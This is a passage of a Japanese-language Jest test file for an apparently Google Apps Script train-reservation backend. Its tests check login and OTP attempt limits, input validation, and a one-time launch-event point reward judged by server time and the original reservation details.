      expect(grid[2][HEADERS.indexOf('座席番号')]).toBe('自由席×3');
      refused(send({ orderId: 'EQ-3', seatNo: '自由席×7', totalPrice: 5250, items: [] }));
      expect(send({ orderId: 'EQ-4', seatNo: '自由席×0', totalPrice: 0, items: [] })).toMatchObject({ status: 'error' });
    });

    it('座席番号が1席でも、複数席でも、更新(デリバリーを足す)は通る', () => {
      expect(send({ seatNo: '1A,1B', totalPrice: 4800, items: [] }).status).toBe('success');
      expect(send({ seatNo: '1A,1B', totalPrice: 5600, items: [item(1)] }).status).toBe('success');
      expect(grid.length).toBe(2);
    });

    it('複数席の予約のポイントは、合計の3%を1回だけ(席の数でかけ算しない)', () => {
      expect(send({ seatNo: '1A,1B,1C', totalPrice: 7200, items: [] }).status).toBe('success');
      expect(balance()).toBe(Math.floor(7200 * 0.03));
    });

    it('デリバリーを席ごとに割り振ると、明細に残る(席の数・個数の範囲のものだけ)', () => {
      const send3 = (items: unknown[]) => send({ seatNo: '1A,1B,1C', totalPrice: 7200, items });
      expect(send3([{ name: '駅弁', quantity: 3, price: 800, seats: { '1A': 1, '1C': 2, '9Z': 4 } }, { name: 'お茶', quantity: 2, price: 150, seats: { '1B': 3 } }, { name: '菓子', quantity: 1, price: 300 }]).status).toBe('success');
      const detail = JSON.parse(String(grid[1][grid[0].indexOf('明細')]));
      expect(detail.items).toEqual([
        { name: '駅弁', quantity: 3, price: 800, seats: { '1A': 1, '1C': 2 } },
        { name: 'お茶', quantity: 2, price: 150 },
        { name: '菓子', quantity: 1, price: 300 },
      ]);
    });
  });
});

// ---- ログイン・登録の入口: 回数制限(同時に送っても抜けられない)と、入力の形・長さ ----
describe('ログインの回数制限と入力の検査', () => {
  const PW = 'Abcd1!ef';
  let cache: Record<string, string>;
  let lockFails: boolean;
  let lookups: string[];
  let counterAtLookup: number[];

  const wrong = { status: 'error', message: 'メールアドレスまたはパスワードが正しくありません。' };

  beforeEach(() => {
    cache = {};
    lockFails = false;
    lookups = [];
    counterAtLookup = [];
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void delete cache[k],
      }),
    };
    gas.LockService = {
      getScriptLock: () => ({
        waitLock: () => {
          if (lockFails) throw new Error('busy');
        },
        releaseLock: () => undefined,
      }),
    };
    gas.loginFailureKey = (email: string) => 'fail:' + email;
    gas.currentPasswordIterations = () => 1000; // テストでは、計算を軽くする
    gas.Utilities = { ...gas.Utilities, getUuid: () => 'new-salt' };
    gas.hashPassword = (pw: string, salt: string) => 'h(' + pw + ',' + salt + ')';
    gas.createSessionToken = (id: string) => 'tok-' + id;
    gas.findMemberByEmail = (email: string) => {
      lookups.push(email);
      counterAtLookup.push(Number(cache['fail:' + email] ?? 0));
      return email === 'taro@example.com'
        ? { memberId: 'NZ-1', name: '太郎', email, salt: 's', passwordHash: 'h(' + PW + ',s)', rank: 'レギュラー', joinDate: '2026-10-01', lineUserId: '' }
        : null;
    };
  });

  it('ふつうのログインは通る(メールの大文字・前後の空白は、そろえる)', () => {
    const r = gas.handleLogin('  Taro@Example.com ', PW);
    expect(r).toMatchObject({ status: 'success', sessionToken: 'tok-NZ-1', user: { memberId: 'NZ-1', name: '太郎' } });
  });

  it('5回続けて間違えると、正しいパスワードでも、しばらく断る', () => {
    for (let i = 0; i < 5; i++) expect(gas.handleLogin('taro@example.com', 'bad' + i)).toEqual(wrong);
    expect(gas.handleLogin('taro@example.com', PW)).toMatchObject({ status: 'error', message: expect.stringContaining('しばらく') });
  });

  it('4回間違えたあと、正しければ通り、回数は消える(ふつうのログインは、締め出されない)', () => {
    for (let i = 0; i < 4; i++) gas.handleLogin('taro@example.com', 'bad' + i);
    expect(gas.handleLogin('taro@example.com', PW).status).toBe('success');
    for (let i = 0; i < 4; i++) expect(gas.handleLogin('taro@example.com', 'bad' + i)).toEqual(wrong);
    expect(gas.handleLogin('taro@example.com', PW).status).toBe('success');
  });

  it('メールごとに数える(ほかのメールの失敗に、巻き込まれない)', () => {
    for (let i = 0; i < 5; i++) gas.handleLogin('other@example.com', 'bad' + i);
    expect(gas.handleLogin('taro@example.com', PW).status).toBe('success');
  });

  it('試す回数は、パスワードを確かめる前に確保する(確かめている最中に同時に送られても、5回を超えて試せない)', () => {
    let nested = false;
    const lookup = gas.findMemberByEmail;
    gas.findMemberByEmail = (email: string) => {
      if (!nested) {
        nested = true;
        // 1回目を確かめているあいだに、ほかの20回が同時に届いたとする
        for (let i = 0; i < 20; i++) gas.handleLogin('taro@example.com', 'guess' + i);
      }
      return lookup(email);
    };
    gas.handleLogin('taro@example.com', 'first');
    expect(lookups.length).toBe(5); // 確かめられたのは、5回だけ
    expect(counterAtLookup[0]).toBeGreaterThanOrEqual(1); // 確かめる時点で、もう数えてある
  });

  it('止まっているあいだは、ロックを待たずに断る。ロックを取れないときは、確かめずに、混み合っていると返す', () => {
    cache['fail:taro@example.com'] = '5';
    lockFails = true;
    expect(gas.handleLogin('taro@example.com', PW)).toMatchObject({ message: expect.stringContaining('しばらく') });
    cache = {};
    expect(gas.handleLogin('taro@example.com', PW)).toMatchObject({ status: 'error', message: expect.stringContaining('混み合って') });
    expect(lookups).toEqual([]);
  });

  it('型違い・空・巨大な入力は、台帳も回数も見ずに、ふつうの失敗と同じ文言で断る', () => {
    const bad: Array<[unknown, unknown]> = [
      [undefined, PW], [null, PW], ['', PW], ['   ', PW], [123, PW], [{ a: 1 }, PW], [['taro@example.com'], PW],
      ['taro@example.com', undefined], ['taro@example.com', null], ['taro@example.com', ''], ['taro@example.com', 123456], ['taro@example.com', ['x']],
      ['a'.repeat(255), PW], ['taro@example.com', 'x'.repeat(129)], ['x'.repeat(100000), 'y'.repeat(100000)],
    ];
    bad.forEach(([e, p], i) => expect(gas.handleLogin(e, p), `#${i}`).toEqual(wrong));
    expect(lookups).toEqual([]);
    expect(Object.keys(cache)).toEqual([]);
  });

  it('上限ちょうど(メール254文字・パスワード128文字)は、受け付ける', () => {
    const longEmail = 'a'.repeat(242) + '@example.com'; // 254文字
    expect(longEmail.length).toBe(254);
    gas.handleLogin(longEmail, 'P'.repeat(128));
    expect(lookups).toEqual([longEmail]);
  });

  it('アカウント削除も、同じ回数制限と入力の検査を通る', () => {
    for (let i = 0; i < 5; i++) expect(gas.handleDeleteAccount('taro@example.com', 'bad' + i)).toEqual(wrong);
    expect(gas.handleDeleteAccount('taro@example.com', PW)).toMatchObject({ message: expect.stringContaining('しばらく') });
    expect(gas.handleDeleteAccount({ a: 1 }, PW)).toEqual(wrong);
    expect(gas.handleDeleteAccount('taro@example.com', 'x'.repeat(129))).toEqual(wrong);
  });
});

describe('会員の登録の入力の検査と、認証コードの回数制限', () => {
  let cache: Record<string, string>;
  let appended: unknown[][];
  let lockFails: boolean;
  const PW = 'Abcd1!ef';
  const EMAIL = 'hanako@example.com';

  beforeEach(() => {
    cache = { line_otp_ABC234: JSON.stringify({ code: '123456', lineUserId: 'U1' }) };
    appended = [];
    lockFails = false;
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void delete cache[k],
      }),
    };
    gas.LockService = {
      getScriptLock: () => ({
        waitLock: () => {
          if (lockFails) throw new Error('busy');
        },
        releaseLock: () => undefined,
      }),
    };
    gas.findMemberByEmail = () => null;
    gas.getOrCreateMembersSheet = () => ({
      getDataRange: () => ({ getValues: () => [['会員ID']] }),
      appendRow: (r: unknown[]) => void appended.push(r),
    });
    gas.Utilities = { ...gas.Utilities, getUuid: () => 'salt' };
    gas.hashPassword = () => 'hash';
    gas.createSessionToken = () => 'tok';
  });

  const register = (o: Partial<Record<'email' | 'pw' | 'token' | 'code' | 'name', unknown>> = {}) =>
    gas.handleVerifyLineAndRegister(
      'email' in o ? o.email : EMAIL,
      'pw' in o ? o.pw : PW,
      'token' in o ? o.token : 'ABC234',
      'code' in o ? o.code : '123456',
      o.name
    );
  const refused = (r: { status: string }) => {
    expect(r.status).toBe('error');
    expect(appended).toEqual([]);
  };

  it('ふつうの登録は通る(日本語の名前30文字・長めのメール・128文字のパスワードも)', () => {
    expect(register({ name: '神埼太郎' }).status).toBe('success');
    cache.line_otp_ABC234 = JSON.stringify({ code: '123456', lineUserId: 'U1' });
    expect(register({ name: '神'.repeat(30), email: 'a'.repeat(100) + '@example.com' }).status).toBe('success');
    cache.line_otp_ABC234 = JSON.stringify({ code: '123456', lineUserId: 'U1' });
    expect(register({ pw: 'Aa1!' + 'x'.repeat(124) }).status).toBe('success');
    expect(appended.length).toBe(3);
  });

  it('表示名が31文字以上・文字でないときは、断る。渡さないとき・空のときは、メールの@の前(30文字まで)', () => {
    refused(register({ name: 'あ'.repeat(31) }));
    refused(register({ name: { a: 1 } }));
    refused(register({ name: 42 }));
    expect(register({ name: '' }).user.name).toBe('hanako');
    cache.line_otp_ABC234 = JSON.stringify({ code: '123456', lineUserId: 'U1' });
    expect(register({ email: 'b'.repeat(40) + '@example.com' }).user.name).toBe('b'.repeat(30));
  });

  it('メールが255文字以上・文字でない・形がおかしいときは、断る', () => {
    refused(register({ email: 'a'.repeat(243) + '@example.com' }));
    [undefined, null, 5, {}, [EMAIL], '', 'no-at-sign', 'a@b'].forEach((e) => refused(register({ email: e })));
  });

  it('パスワードが129文字以上・文字でないときは、断る(文言は、既存の言い方に合わせる)', () => {
    expect(register({ pw: 'Aa1!' + 'x'.repeat(125) })).toMatchObject({ message: 'パスワードは128文字以内で入力してください。' });
    [undefined, null, 123456, {}, ['Abcd1!ef']].forEach((p) => refused(register({ pw: p })));
  });

  it('合言葉・認証コードが、文字でない・空のときは、断る(例外にならない)', () => {
    [undefined, null, 5, {}, ['ABC234']].forEach((t) => refused(register({ token: t })));
    [undefined, null, '', '000000', 'abcdef', {}].forEach((c) => refused(register({ code: c })));
  });

  it('認証コードは5回まで。5回目の間違いで、合言葉が無効になり、正しいコードでも通らない', () => {
    for (let i = 0; i < 4; i++) expect(register({ code: '00000' + i })).toMatchObject({ message: '認証コードが正しくありません。' });
    expect(register({ code: '000009' })).toMatchObject({ message: expect.stringContaining('無効') });
    refused(register());
  });

  it('認証コードを試す回数は、確かめる前に確保する(5回試したあとは、正しいコードでも、確かめずに断る)', () => {
    cache['line_otp_fail_ABC234'] = '5'; // すでに5回試した
    expect(register({ code: '123456' })).toMatchObject({ status: 'error', message: expect.stringContaining('無効') });
    expect(cache['line_otp_ABC234']).toBeUndefined();
    expect(appended).toEqual([]);
  });

  it('ロックを取れないときは、確かめずに、混み合っていると返す', () => {
    lockFails = true;
    expect(register({ code: '123456' })).toMatchObject({ status: 'error', message: expect.stringContaining('混み合って') });
    expect(appended).toEqual([]);
  });
});

// ---- 公開記念イベントのごほうび(claimEventTare): サーバーで判定して、1人1回だけ ----
describe('公開記念イベントのごほうび(claimEventTare)', () => {
  const H = ['予約日時', '予約番号', 'LINE_USER_ID', '列車名', '号車', '座席番号', '席種', '乗車駅', '降車駅', '合計金額', 'ステータス', '会員ID', '予約日', '出発時刻', '到着時刻', '乗車日時', '初回登録日時', '初回の内容'];
  const jst = (s: string) => Date.parse(s + '+09:00');
  const START = jst('2026-11-01T00:00:00');
  let grid: unknown[][];
  let now: number;
  let cache: Record<string, string>;
  let props: Record<string, string>;
  let lockFails: boolean;

  const resv = (o: Record<string, unknown> = {}) => {
    const v: Record<string, unknown> = {
      予約日時: '2026/11/01 00:10:00', 予約番号: 'EQ-100', LINE_USER_ID: '', 列車名: '特急めぐり 15号', 号車: 1, 座席番号: '1A', 席種: '指定席',
      乗車駅: '東京駅', 降車駅: '土浦駅', 合計金額: 3000, ステータス: '予約確定', 会員ID: 'M1', 予約日: '2026-11-01', 出発時刻: '10:05',
      到着時刻: '12:00', 乗車日時: '', 初回登録日時: '2026/11/01 09:00:00', ...o,
    };
    // 判定は、最初に登録された内容だけを見る。指定がなければ、いまの列と同じ内容で、最初に登録されたことにする
    if (!('初回の内容' in o)) v['初回の内容'] = JSON.stringify({ train: v['列車名'], from: v['乗車駅'], to: v['降車駅'], date: v['予約日'], dep: v['出発時刻'] });
    return H.map((h) => v[h]);
  };
  const claim = (orderId: unknown = 'EQ-100', token = 'ok') => gas.handleClaimEventTare(token, orderId);
  const ledgerRows = () => rows.slice(1).filter((r) => r[1] === 'M1');

  beforeEach(() => {
    grid = [[...H], resv()];
    now = jst('2026-11-01T10:42:00'); // 10:05発 + 36分40秒より後
    cache = {};
    props = {};
    lockFails = false;
    gas.nowMs = () => now;
    gas.getDataSpreadsheet = () => ({ getSheetByName: () => ({ getDataRange: () => ({ getValues: () => grid.map((r) => [...r]) }) }) });
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void delete cache[k],
      }),
    };
    gas.LockService = {
      getScriptLock: () => ({
        waitLock: () => {
          if (lockFails) throw new Error('busy');
        },
        releaseLock: () => undefined,
      }),
    };
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? '' }) };
    put('welcome', 'welcome', 100);
  });

  it('条件を満たせば、350ptと名札が付く(額は、サーバーの定数)', () => {
    const r = claim();
    expect(r).toMatchObject({ status: 'success', added: true, points: 350, balance: 450 });
    const last = rows[rows.length - 1];
    expect(last.slice(1, 5)).toEqual(['M1', 'event', 'event:tare', 350]);
    expect(String(last[5])).toContain('味覚捜査班');
  });

  it('二重に押しても、1回だけ(台帳に同じ行を2つ作らない)', () => {
    claim();
    expect(claim()).toMatchObject({ status: 'success', added: false, points: 0, balance: 450 });
    expect(ledgerRows().filter((r) => r[3] === 'event:tare').length).toBe(1);
  });

  it('ポイントの付与の1日の上限は、このイベントに効かない', () => {
    for (let i = 0; i < 7; i++) put('reservation', `reservation:X${i}`, 1500); // きょうの上限(10000pt)を使い切った状態
    expect(claim()).toMatchObject({ status: 'success', added: true, points: 350 });
  });

  it('サーバーの時刻が、2026-11-01 0:00より前なら、付かない', () => {
    grid[1] = resv({ 予約日: '2026-10-31', 出発時刻: '10:05', 初回登録日時: '2026/10/31 09:00:00' });
    now = jst('2026-10-31T23:59:59');
    expect(claim()).toMatchObject({ status: 'error', code: 'event_not_yet' });
    now = jst('2026-11-01T10:42:00');
    expect(claim()).toMatchObject({ status: 'error', code: 'event_not_yet' }); // 乗車日時が、開始より前
    expect(ledgerRows().length).toBe(1);
  });

  it('発車から36分40秒(2200秒)たつまでは付かない。ちょうどで付く', () => {
    now = jst('2026-11-01T10:41:39');
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
    now = jst('2026-11-01T10:41:40');
    expect(claim().status).toBe('success');
  });

  it('端末から送った時刻・額は、見ない(予約番号だけ受け取る)', () => {
    now = jst('2026-11-01T10:00:00');
    expect(gas.handleClaimEventTare('ok', 'EQ-100', 99999, '2000-01-01')).toMatchObject({ code: 'event_not_yet' });
    expect(gas.handleClaimEventTare.length).toBe(2);
  });

  it('降りる駅が、土浦・ひたちなか海浜公園・日立なら通り、それ以外(柏・松戸など)は断る', () => {
    ['土浦', 'ひたちなか海浜公園駅', '日立'].forEach((d, i) => {
      rows.length = 2;
      cache = {};
      grid[1] = resv({ 降車駅: d });
      expect(claim().status, d).toBe('success');
      rows.splice(2); // 受け取りの行を消して、次を試す
      rows[1] = ['t', 'M1', 'welcome', 'welcome', 100, 'x'];
      void i;
    });
    ['柏', '松戸', '北千住', '東京', '大宮', ''].forEach((d) => {
      cache = {};
      grid[1] = resv({ 降車駅: d });
      expect(claim(), d).toMatchObject({ code: 'event_not_yet' });
    });
  });

  it('東京発でない・特急めぐりでない・取り消し・ほかの会員の予約・予約番号が違う、は断る', () => {
    const bad: Array<Record<string, unknown>> = [
      { 乗車駅: '松戸駅' }, { 乗車駅: '土浦駅', 降車駅: '日立駅' }, { 列車名: '特急あやみ 101号' }, { 列車名: '特急Nライナー 3号' },
      { ステータス: 'キャンセル' }, { 会員ID: 'M2' }, { 予約番号: 'EQ-200' },
    ];
    bad.forEach((o) => {
      cache = {};
      grid[1] = resv(o);
      expect(claim(), JSON.stringify(o)).toMatchObject({ code: 'event_not_yet' });
    });
    expect(ledgerRows().length).toBe(1);
  });

  it('始発(5:05)と、ダイヤにない時刻は、対象外。5:35から23:05までの30分おきは通る', () => {
    ['05:05', '05:36', '05:00', '00:05', '04:35', '23:35', '10:00', '24:05', 'abc', ''].forEach((t) => {
      cache = {};
      grid[1] = resv({ 出発時刻: t, 初回登録日時: '2026/11/01 00:01:00' }); // 登録の時刻は、ほかの条件で断られないように、早くしておく
      now = jst('2026-11-02T12:00:00');
      expect(claim(), t).toMatchObject({ code: 'event_not_yet' });
    });
    ['05:35', '06:05', '12:35', '23:05'].forEach((t) => {
      cache = {};
      rows.splice(2);
      grid[1] = resv({ 出発時刻: t, 予約日: '2026-11-01', 初回登録日時: '2026/11/01 00:30:00' });
      now = jst('2026-11-02T12:00:00');
      expect(claim().status, t).toBe('success');
    });
  });

  it('予約が、発車の5分前より後に、サーバーへ登録されたものは、付かない(5分前ちょうどは、通る)', () => {
    grid[1] = resv({ 初回登録日時: '2026/11/01 10:00:01' });
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
    grid[1] = resv({ 初回登録日時: '2026/11/01 10:00:00' });
    expect(claim().status).toBe('success');
  });

  it('登録の時刻が無い・読めない予約(公開前の古い形)は、例外にならず、対象外', () => {
    ['', undefined, 'きのう', 12345, '2026-11-01'].forEach((v) => {
      cache = {};
      grid[1] = resv({ 初回登録日時: v });
      expect(claim(), String(v)).toMatchObject({ code: 'event_not_yet' });
    });
    // 列そのものが無い古い台帳・見出ししか無い台帳・台帳が無い
    const oldHeaders = H.filter((h) => h !== '初回登録日時' && h !== '乗車日時');
    grid = [[...oldHeaders], oldHeaders.map(() => 'x')];
    cache = {};
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
    grid = [[...H]];
    cache = {};
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
    gas.getDataSpreadsheet = () => ({ getSheetByName: () => null });
    cache = {};
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
  });

  it('日付の型で入っている登録日時も、読める', () => {
    const ctxDate = (iso: string) => vm.runInContext(`new Date('${iso}')`, gas); // 台帳の読み出しと同じ世界の Date
    grid[1] = resv({ 初回登録日時: ctxDate('2026-11-01T09:00:00+09:00') });
    gas.Utilities = {
      formatDate: (d: Date, _tz: string, pattern: string) => {
        const j = new Date(d.getTime() + 9 * 3600 * 1000).toISOString();
        const [y, mo, da] = [j.slice(0, 4), j.slice(5, 7), j.slice(8, 10)];
        return pattern === 'yyyy-MM-dd' ? `${y}-${mo}-${da}` : `${y}/${mo}/${da} ${j.slice(11, 19)}`;
      },
    };
    expect(claim().status).toBe('success');
  });

  it('おかしな予約番号(文字でない・空・長すぎる・記号)は、断る', () => {
    [undefined, null, 5, {}, ['EQ-100'], '', 'x'.repeat(41), 'EQ 100', 'EQ_100'].forEach((o) => {
      cache = {};
      const r = gas.handleClaimEventTare('ok', o); // (claim() は、undefined を既定の番号にするので、直接呼ぶ)
      expect([String(o), r.code]).toEqual([String(o), 'event_not_yet']);
    });
  });

  it('断りの返事は、何が足りないかを区別しない(同じ文言・同じ code)', () => {
    const reasons = [{ 降車駅: '柏' }, { 出発時刻: '05:05' }, { ステータス: 'キャンセル' }, { 初回登録日時: '2026/11/01 10:30:00' }];
    const replies = reasons.map((o) => {
      cache = {};
      grid[1] = resv(o);
      return claim();
    });
    replies.forEach((r) => expect(r).toEqual(replies[0]));
    expect(replies[0]).toEqual({ status: 'error', code: 'event_not_yet', message: 'まだ対象ではありません。' });
  });

  it('総当たりを防ぐ: 5回まで。止まったあとは、条件を満たしても、しばらく断る。成功すると、回数は消える', () => {
    grid[1] = resv({ 降車駅: '柏' });
    for (let i = 0; i < 5; i++) expect(claim()).toMatchObject({ code: 'event_not_yet' });
    grid[1] = resv();
    expect(claim()).toMatchObject({ status: 'error', code: 'event_locked' });
    cache = {}; // 10分たった
    expect(claim().status).toBe('success');
    expect(cache['event_tare_try_M1']).toBeUndefined();
  });

  it('止まっているときは、ロックを待たずに断る。ロックを取れないときは、確かめずに混み合っていると返す', () => {
    cache['event_tare_try_M1'] = '5';
    lockFails = true;
    expect(claim()).toMatchObject({ code: 'event_locked' });
    cache = {};
    expect(claim()).toMatchObject({ status: 'error', code: 'event_busy' });
    expect(ledgerRows().length).toBe(1);
  });

  it('試す回数は、確かめる前に確保する(確かめている最中に同時に届いても、5回を超えて試せない)', () => {
    let nested = false;
    let checks = 0;
    const base = gas.isEventTareEligible;
    gas.isEventTareEligible = (...a: unknown[]) => {
      checks++;
      if (!nested) {
        nested = true;
        for (let i = 0; i < 20; i++) claim();
      }
      return base(...a);
    };
    claim();
    expect(checks).toBeLessThanOrEqual(5);
  });

  it('ログインの有効期限が切れているときは、断る。最初の同期の前は、付けない', () => {
    expect(claim('EQ-100', 'bad')).toMatchObject({ status: 'error', code: 'session' });
    rows.length = 1; // 台帳が空(同期の前)
    expect(claim().status).toBe('error');
    expect(rows.length).toBe(1);
  });

  it('アプリから、判定なしで、受け取ることはできない(earnEventReward・端末の申告・コード)', () => {
    expect(gas.handleEarnEventReward('ok', 'tare')).toMatchObject({ status: 'error' });
    expect(gas.eventRewardsFrom({ eventRewards: ['tare', 'event:tare'] })).toEqual([]);
    expect(vm.runInContext('EVENT_REWARD_TABLE.tare', gas)).toBeUndefined();
    expect(ledgerRows().length).toBe(1);
  });

  it('スクリプトプロパティで、開始を前にずらせる(公開前の動作確認用。ふだんは、設定しない)', () => {
    grid[1] = resv({ 予約日: '2026-10-31', 初回登録日時: '2026/10/31 09:00:00' });
    now = jst('2026-10-31T10:42:00');
    expect(claim()).toMatchObject({ code: 'event_not_yet' });
    props.EVENT_TARE_START_MS = String(jst('2026-10-30T00:00:00'));
    expect(claim().status).toBe('success');
  });

  it('受け取り済みかを、アカウントのデータに入れる(eventTareCleared)', () => {
    const build = () => gas.buildAccountData('M1', gas.readMemberPoints('M1'), { codes: [] }, { stage: 1, stamps: [], cleared: false });
    gas.getOrCreateSheetWithHeaders = () => ({ getDataRange: () => ({ getValues: () => rows.map((r) => [...r]) }), appendRow: (r: unknown[]) => void rows.push(r) });
    expect(build().eventTareCleared).toBe(false);
    claim();
    expect(build().eventTareCleared).toBe(true);
  });
});

describe('予約の最初の登録の日時(初回登録日時)', () => {
  const H = ['予約日時', '予約番号', 'LINE_USER_ID', '列車名', '号車', '座席番号', '席種', '乗車駅', '降車駅', '合計金額', 'ステータス', '会員ID', '予約日', '出発時刻', '到着時刻', '乗車日時', '初回登録日時'];
  let grid: unknown[][];
  let clock: string;

  beforeEach(() => {
    grid = [[...H]];
    clock = '2026/11/01 09:00:00';
    const sheet = {
      getDataRange: () => ({ getValues: () => grid.map((r) => [...r]) }),
      appendRow: (r: unknown[]) => void grid.push([...r]),
      getLastRow: () => grid.length,
      getLastColumn: () => grid[0].length,
      getRange: (row: number, col: number) => ({
        getValues: () => [grid[row - 1].slice(col - 1, col)],
        setValue: (v: unknown) => void (grid[row - 1][col - 1] = v),
        setValues: (vs: unknown[][]) => vs.forEach((r, i) => r.forEach((v, j) => void (grid[row - 1 + i][col - 1 + j] = v))),
        setNumberFormat: () => undefined,
      }),
    };
    gas.verifySessionToken = () => 'M1';
    gas.findMemberById = () => ({ memberId: 'M1', lineUserId: '' });
    gas.getOrCreateReservationsSheet = () => sheet;
    gas.nowText = () => clock;
    gas.Utilities = { formatDate: () => '2026/11/01 12:00:00' };
  });

  const send = (total: number) =>
    gas.handleCreateReservation('t', {
      orderId: 'EQ-1', trainName: '特急めぐり 15号', carNo: 1, seatNo: '1A', seatType: '指定席', boardingStation: '東京駅', destinationStation: '土浦駅',
      totalPrice: total, reservedDate: '2026-11-01', departureTime: '10:05', arrivalTime: '12:00',
    }, false);

  it('最初に登録された日時を残し、更新(デリバリーの追加など)では、変えない', () => {
    send(3000);
    expect(grid[1][H.indexOf('初回登録日時')]).toBe('2026/11/01 09:00:00');
    clock = '2026/11/01 11:30:00'; // 発車のあとに、デリバリーを足した
    send(4000);
    expect(grid[1][H.indexOf('初回登録日時')]).toBe('2026/11/01 09:00:00');
    expect(grid[1][H.indexOf('合計金額')]).toBe(4000);
  });
});

describe('イベントの判定は、最初の内容だけを見る(更新で書き換えても迂回できない)', () => {
  it('いまの列を書き換えても、最初の内容が条件を満たさなければ、付かない', () => {
    const H = ['予約日時', '予約番号', 'LINE_USER_ID', '列車名', '号車', '座席番号', '席種', '乗車駅', '降車駅', '合計金額', 'ステータス', '会員ID', '予約日', '出発時刻', '到着時刻', '乗車日時', '初回登録日時', '初回の内容'];
    const first = JSON.stringify({ train: '特急めぐり 15号', from: '東京駅', to: '土浦駅', date: '2026-12-31', dep: '10:05' }); // 遠い日付で登録
    const row = ['', 'EQ-100', '', '特急めぐり 15号', 1, '1A', '指定席', '東京駅', '土浦駅', 3000, '予約確定', 'M1', '2026-11-01', '10:05', '12:00', '', '2026/11/01 09:00:00', first]; // いまの列は、過去の発車に書き換え済み
    gas.nowMs = () => Date.parse('2026-11-01T10:42:00+09:00');
    gas.getDataSpreadsheet = () => ({ getSheetByName: () => ({ getDataRange: () => ({ getValues: () => [H, row] }) }) });
    gas.CacheService = { getScriptCache: () => ({ get: () => null, put: () => undefined, remove: () => undefined }) };
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: () => '' }) };
    rows.push(['t', 'M1', 'welcome', 'welcome', 100, 'x']);
    expect(gas.handleClaimEventTare('ok', 'EQ-100')).toMatchObject({ code: 'event_not_yet' });
    row[17] = ''; // 最初の内容が無い(公開前の古い予約)・読めない
    expect(gas.handleClaimEventTare('ok', 'EQ-100')).toMatchObject({ code: 'event_not_yet' });
    row[17] = '{こわれた';
    expect(gas.handleClaimEventTare('ok', 'EQ-100')).toMatchObject({ code: 'event_not_yet' });
  });
});

// ---- 公開記念イベントに参加した時刻(joinEventTare): サーバーの時刻で、会員ごとに1回だけ ----
describe('公開記念イベントの参加の時刻(joinEventTare)', () => {
  const jst = (s: string) => Date.parse(s + '+09:00');
  let joinRows: unknown[][];
  let now: number;
  let cache: Record<string, string>;
  let props: Record<string, string>;
  let lockFails: boolean;

  const joinSheet = () => ({
    getDataRange: () => ({ getValues: () => joinRows.map((r) => [...r]) }),
    appendRow: (r: unknown[]) => void joinRows.push(r),
    deleteRow: (n: number) => void joinRows.splice(n - 1, 1),
  });

  beforeEach(() => {
    joinRows = [['会員ID', 'イベント', '参加時刻(ms)', '日時']];
    now = jst('2026-11-01T09:00:00');
    cache = {};
    props = {};
    lockFails = false;
    gas.nowMs = () => now;
    gas.nowText = () => '2026/11/01 09:00:00';
    gas.getDataSpreadsheet = () => ({ getSheetByName: (n: string) => (n === 'イベント参加' ? joinSheet() : null) });
    gas.getOrCreateSheetWithHeaders = (n: string) => (n === 'イベント参加' ? joinSheet() : { getDataRange: () => ({ getValues: () => rows.map((r) => [...r]) }), appendRow: (r: unknown[]) => void rows.push(r) });
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void delete cache[k],
      }),
    };
    gas.LockService = {
      getScriptLock: () => ({
        waitLock: () => {
          if (lockFails) throw new Error('busy');
        },
        releaseLock: () => undefined,
      }),
    };
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? '' }) };
  });

  const join = (token = 'ok') => gas.handleJoinEventTare(token);

  it('ふつうに、サーバーの時刻で記録される', () => {
    expect(join()).toEqual({ status: 'success', joinedAt: now, added: true });
    expect(joinRows.length).toBe(2);
    expect(joinRows[1].slice(0, 3)).toEqual(['M1', 'tare', now]);
  });

  it('2回目以降は、記録ずみの時刻を返すだけ(上書きしない・行を足さない)', () => {
    const first = now;
    join();
    now += 3600 * 1000;
    expect(join()).toEqual({ status: 'success', joinedAt: first, added: false });
    for (let i = 0; i < 10; i++) join();
    expect(joinRows.length).toBe(2);
    expect(joinRows[1][2]).toBe(first);
  });

  it('同時に送られても、1回だけ(ロックの中で、もう一度確かめる)', () => {
    const read = gas.readEventJoinedAt;
    let calls = 0;
    gas.readEventJoinedAt = (id: string) => (++calls === 1 ? null : read(id) ?? 111); // ロックを待つあいだに、ほかが書いた
    expect(join()).toEqual({ status: 'success', joinedAt: 111, added: false });
    expect(joinRows.length).toBe(1);
  });

  it('ほかの会員の記録は、混ざらない', () => {
    joinRows.push(['M2', 'tare', 12345, 'x']);
    expect(join()).toMatchObject({ added: true, joinedAt: now });
    expect(joinRows.length).toBe(3);
  });

  it('開始(2026-11-01 0:00)より前は、断る(code: event_not_started・何も書かない)', () => {
    now = jst('2026-10-31T23:59:59');
    expect(join()).toEqual({ status: 'error', code: 'event_not_started', message: 'まだ受け付けていません。' });
    expect(joinRows.length).toBe(1);
    now = jst('2026-11-01T00:00:00');
    expect(join().status).toBe('success');
  });

  it('スクリプトプロパティで、開始を前にずらせる(公開前の動作確認用)', () => {
    now = jst('2026-10-30T12:00:00');
    expect(join()).toMatchObject({ code: 'event_not_started' });
    props.EVENT_TARE_START_MS = String(jst('2026-10-30T00:00:00'));
    expect(join().status).toBe('success');
  });

  it('ログインの有効期限が切れているときは、断る', () => {
    expect(join('bad')).toMatchObject({ status: 'error', code: 'session' });
    expect(joinRows.length).toBe(1);
  });

  it('記録できていない会員の試しは、5回/10分まで。止まったあとは、開始後でも、しばらく断る', () => {
    now = jst('2026-10-31T10:00:00');
    for (let i = 0; i < 5; i++) expect(join()).toMatchObject({ code: 'event_not_started' });
    now = jst('2026-11-01T10:00:00');
